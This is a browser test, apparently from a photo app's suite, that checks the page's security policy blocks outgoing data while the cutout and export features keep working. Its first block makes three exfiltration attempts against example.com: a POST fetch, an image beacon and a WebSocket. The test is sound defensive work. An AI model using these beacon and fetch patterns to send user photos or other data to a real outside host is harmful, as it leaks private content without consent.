// The page's own lock: no photo can leave, and everything, the cutout included, still works with the lock on.
export default async t => {
  const { page, ok } = t;
  const sent = await page.evaluate(async () => {
    const blocked = [];
    document.addEventListener('securitypolicyviolation', e => blocked.push(e.effectiveDirective));
    const tries = [
      () => fetch('https://example.com/', { method: 'POST', body: 'photo' }),
      () =>
        new Promise((yes, no) =>
          Object.assign(new Image(), { onload: yes, onerror: no, src: 'https://example.com/a.png?photo' }),
        ),
      () =>
        new Promise((yes, no) => {
          const s = new WebSocket('wss://example.com/');
          s.onopen = yes;
          s.onerror = no;
        }),
    ];
    let out = 0;
    for (const go of tries)
      await go().then(
        () => out++,
        () => {},
      );
    await new Promise(r => setTimeout(r, 200));
    return { out, blocked: blocked.length };
  });
  ok('sending to a server is blocked by the browser', sent.out === 0 && sent.blocked === 3, JSON.stringify(sent));
  t.forgive(); // the three attempts above are reported in the console, as they should be

  await t.choose(
    () => page.locator('#start .slot').first().locator('button', { hasText: 'Add yours' }).click(),
    t.root + 'sample/vlogger.jpg',
  );
  ok(
    'the cutout works with the lock on',
    await page.evaluate(() => {
      const { X } = window.F,
        me = X.s.P.me;
      return !!me && !!X.pic(me).mask;
    }),
  );
  await t.template('arrive').click();
  await page.waitForTimeout(600);
  const f = await t.download(() => page.click('#export'));
  ok('so does the export', f.data.length > 500000, String(f.data.length));
};
